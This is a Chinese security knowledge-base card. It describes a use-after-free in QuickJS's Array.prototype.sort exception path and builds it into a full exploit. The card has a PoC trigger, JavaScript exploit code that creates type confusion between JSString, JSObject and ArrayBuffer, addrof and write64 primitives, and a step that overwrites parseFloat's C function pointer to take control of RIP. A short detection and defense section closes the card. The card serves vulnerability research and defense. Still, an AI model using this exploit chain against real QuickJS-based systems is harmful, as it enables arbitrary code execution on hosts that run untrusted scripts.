---
id: binary-pwn-heap-quickjs-array-sort-setter-refcount-uaf-type-confusion-arb-rw
title: QuickJS sort/__defineSetter__ 引用计数 UAF：JSObject/JSString/ArrayBuffer 类型混淆 → addrof 与任意读写，覆盖 parseFloat C 函数指针控制 RIP
type: scenario
domain: binary
path: binary/pwn/heap
technique: quickjs-array-sort-setter-refcount-uaf-type-confusion-arb-rw
tags:
- quickjs
- javascript-engine
- uaf
- refcount
- array-sort
- type-confusion
- addrof
- arbitrary-read-write
- arraybuffer
- typed-array
- rip-control
- heap-exploit
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1234
  verified_at: '2026-12-14T08:47:02+08:00'
  notes: 已对照原文全文与全部9张图片核对：ASan UAF 栈、sort 异常路径 JS_FreeValue、refcount 2 到 0、JSString 与 JSObject 同址复用、ArrayBuffer data 重叠、values 指向堆喷区、master 与 slave 伪造读写、parseFloat 对象加 0x30 的 js_parseFloat 指针、RIP 0x41414141 崩溃现场均与原文及完整 exp 一致；偏移依赖 quickjs-2019-07-09 构建，卡内已注明；原文未给受影响版本区间，未设 affected_versions；无未验证点
url: /docs/binary/pwn/heap/binary-pwn-heap-quickjs-array-sort-setter-refcount-uaf-type-confusion-arb-rw/
draft: false
kb_aliases:
- QuickJS UAF
- array sort UAF
- defineSetter 异常
- JSObject 类型混淆
- addrof fakeobj
- parseFloat 函数指针覆盖
- QuickJS 利用
---

## 一句话结论

QuickJS 的 `Array.prototype.sort` 在比较函数/访问器抛异常时，异常清理会对已处理的数组元素执行 `JS_FreeValue` 把引用计数减 1；攻击者用 `a.__defineSetter__(3, ()=>{throw 1;})` 让 sort 访问下标 3 时抛异常，再用 `a[0] = 0` 把同一对象的引用计数减到 0 释放，而 `refcopy[0]` 仍持有悬垂引用（UAF）。利用者用同尺寸的 JSString、JSObject、JSArrayBuffer 反复复用这块内存制造类型混淆，泄露 JSObject 的 shape/prop/values 指针，伪造 values 指向堆喷 TypedArray 得到 addrof 与任意 64 位读写，最后覆盖 parseFloat 的 C 函数指针控制 RIP。

## 原理

- **引用计数被多减**：`js_array_sort` 把数组元素复制到 `ValueSlot *array` 并在异常路径 `for (n = 0; n < pos; n++) JS_FreeValue(ctx, array[n].val)` 释放已处理的元素；`__defineSetter__(3, throw)` 使 sort 访问下标 3 时抛出异常进入该清理路径，`a[0]` 对象被额外 Free 一次。随后 `a[0] = 0` 经 `set_value → JS_FreeValue(old_val)` 再减一次，引用计数从 2（a[0] 与 refcopy 各一份）降到 0，对象被释放；`refcopy[0]` 读取时 `JS_GetPropertyValue → JS_DupValue` 访问已释放内存（ASan 报 heap-use-after-free，分配于 `OP_object → JS_NewObject`，释放于 `set_value → free_object2`）。
- **JSString ↔ JSObject 类型混淆**：释放后先用 `'A'*N.slice(1)` 分配同尺寸 JSString，再释放，再用 `[0x2,...]` 分配 JSObject，使 `refill_0`（JSString）与 `refill_1`（JSObject）指向同一内存；通过 JSString 的 `slice/charCodeAt` 逐 4 字节读出 JSObject 头部（shape@24、prop@32、values@56 等偏移），得到对象字段与堆地址。
- **JSArrayBuffer 复用与伪造 JSObject**：再次释放 `refill_1` 后用 `new Uint32Array(0x48/4)` 分配，使 JSArrayBuffer 的 `data` 指向同一块内存；通过该 TypedArray 写入伪造的 JSObject（values 改成 `values+0x2000`，指向预先堆喷的 Uint32Array 区域），让"JSObject 的 values"落到攻击者可控的堆喷区。
- **addrof**：`refill_0[0] = obj` 通过被伪造 values 的 JSObject 把对象指针写进堆喷数组，再从 `overlap_buf` 读出 64 位值——`addrof(obj)`；用同样方法取 `master`、`slave`、`parseFloat` 的地址。
- **任意读写**：`master`/`slave` 是两个 Uint32Array。用 `refill_1` 把伪造 JSObject 的 values 指向 `master->values` 字段地址，再 `refill_0[0] = slave` 使 master 的 values 指向 slave 对象；之后写 `master[56/4]`、`master[60/4]` 即改写 slave 的 ArrayBuffer data 指针，`slave[0]/[1]` 就变成任意地址的 64 位读写（`write64(addr, val)`）。
- **控制 RIP**：parseFloat 是 `JS_CLASS_C_FUNCTION` 对象，其 C 函数指针位于对象 +0x30；`write64(parseFloat_addr + 0x30, 0x41414141)` 后调用 `parseFloat()`，`js_call_c_function` 执行 `call rax` 跳到 0x41414141（gdb 中 RIP=0x41414141）。
- **为什么可行**：QuickJS 对象头布局固定、同尺寸分配可预测；UAF 让攻击者反复切换同一内存的"解释类型"（字符串/对象/ArrayBuffer），同时获得读对象地址与改对象指针的能力；ASLR 通过泄露 JSObject 字段与堆喷地址绕过。

## 触发条件

- 目标在进程内执行不可信 JavaScript（qjs、嵌入式 QuickJS 等），且版本含该 sort 异常路径的引用计数缺陷（原文基于 quickjs-2019-07-09）。
- 能对数组下标设置抛异常的 setter（`__defineSetter__`/`Object.defineProperty`）并调用 `sort`。
- 无独立进程沙箱/CFI 等强缓解；ASLR 存在但可通过泄露绕过。
- 攻击者知道目标构建的结构体偏移（JSObject/JSString/JSArrayBuffer 布局与函数对象偏移）。

## 利用步骤

1. 用 ASan 构建确认 UAF：触发 sort 异常 + `a[0]=0` 后读取 `refcopy[0]`，确认分配/释放/使用栈。
2. 触发漏洞释放目标 JSObject，用同尺寸 JSString 占位并泄露 JSObject 的 shape/prop/values 指针。
3. 释放 JSString 后用 JSObject 占位、再释放后用 `new Uint32Array(0x48/4)` 占位，伪造 JSObject 的 values 指向堆喷区。
4. 堆喷大量 Uint32Array 并在其中定位 overlap，得到 `overlap_buf/overlap_index`，实现 `addrof`。
5. 用 addrof 取 master/slave/parseFloat 地址；伪造 master->values=slave，写 master 的 values 指针实现 `write64` 任意写。
6. `write64(parseFloat_addr+0x30, 0x41414141)` 覆盖 parseFloat 的 C 函数指针，调用 `parseFloat()` 控制 RIP；实际利用可改为跳 shellcode/ROP 链。

## PoC

触发 UAF：

```javascript
let a = [{hack:0},1,2,3,4];
let refcopy = [a[0]];                 // refcount = 2
a.__defineSetter__(3, ()=>{throw 1;});
try { a.sort((v)=>{ if (v == a[0]) return 0; return 1; }); } catch (e) {}
a[0] = 0;                             // refcount 被多减 -> 对象释放
// refcopy[0] 访问已释放 JSObject（ASan: heap-use-after-free）
```

利用核心（完整 exp 见原文）：

```javascript
// 1) 类型混淆：JSString(refill_0) 与 JSObject(refill_1) 指向同一内存
a[0] = 0x61616161;
refill_0 = 'AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA'.slice(1);
refcopy = 0;
refill_1 = [0x2, 0x2, /* ... 与 a[0] 同尺寸 ... */];

// 2) 读 JSObject 字段：shape@24 / prop@32 / values@56
//    refill_0.slice(i,i+4) + charCodeAt 转 64 位

// 3) JSArrayBuffer 复用并伪造 values 指向堆喷区
refill_1 = 0; x = 0; y = 0;
refill_1 = new Uint32Array(0x48/4);
refill_1.fill(0x41414141);
// 用泄漏数据填充 refill_1，values 改为 values+0x2000

// 4) addrof / 任意写
function addrof(obj) { refill_0[0] = obj; return overlap_buf[overlap_index]; }
function write64(addr, val) {
    master[56/4] = (addr & 0xffffffff) >>> 0;
    master[60/4] = addr / 0x100000000;
    slave[0] = val & 0xffffffff;
    slave[1] = val / 0x100000000;
}
write64(parseFloat_addr + 0x30, 0x41414141);
parseFloat();                         // RIP = 0x41414141
```

说明：偏移（values@56、parseFloat+0x30、0x2000 堆喷距离）依赖 quickjs-2019-07-09 的 64 位构建，换版本/编译选项需重新确定；原文完整 exp 见文章末尾，未在本机复跑。

## 变体与关联

- 同为 QuickJS 堆利用但根因不同：[[binary-pwn-heap-quickjs-put-var-double-pop-uaf-jsruntime-hijack]]（OP_put_var 异常路径双重弹栈，经 JSString 越界读 + TypedArray 任意读写劫持 JSRuntime.mf）。
- JS 引擎通用的 addrof/fakeobj、类型混淆与任意读写原语可参考库内 V8/JSC 系列卡（如 `binary-pwn-browser-v8-fake-array-jstypedarray-dataptr-aar-aaw`、`binary-pwn-browser-jsc-boxdouble-purifynan-fakeobj-jit-rwx`）。
- 变体：覆盖目标可换成其他 `JS_CLASS_C_FUNCTION` 对象（任意内建函数）或 JSRuntime 的分配函数表；UAF 触发可换成其他"异常路径额外 Free 元素"的数组/迭代器方法。
- 边界：引擎已修复、启用独立进程沙箱/CFI、对象布局与偏移不匹配时链不成立。

## 检测与防御

- 升级 QuickJS 到修复版本；不要在进程内直接执行不可信脚本，使用独立进程/容器隔离并限制系统调用。
- 引擎开发：异常清理路径与引用计数所有权必须明确，sort 等保存元素副本的临时数组在异常时避免对同一元素重复 `JS_FreeValue`；用 ASan/UBSan 与 fuzz 覆盖 setter 抛异常等组合。
- 检测：JS 引擎进程异常崩溃/ASan 报告、短时间内大量同尺寸对象/TypedArray 分配、RIP 跳到未映射或攻击者标记地址（如 0x41414141）；嵌入式设备核查 QuickJS 版本与是否启用沙箱。
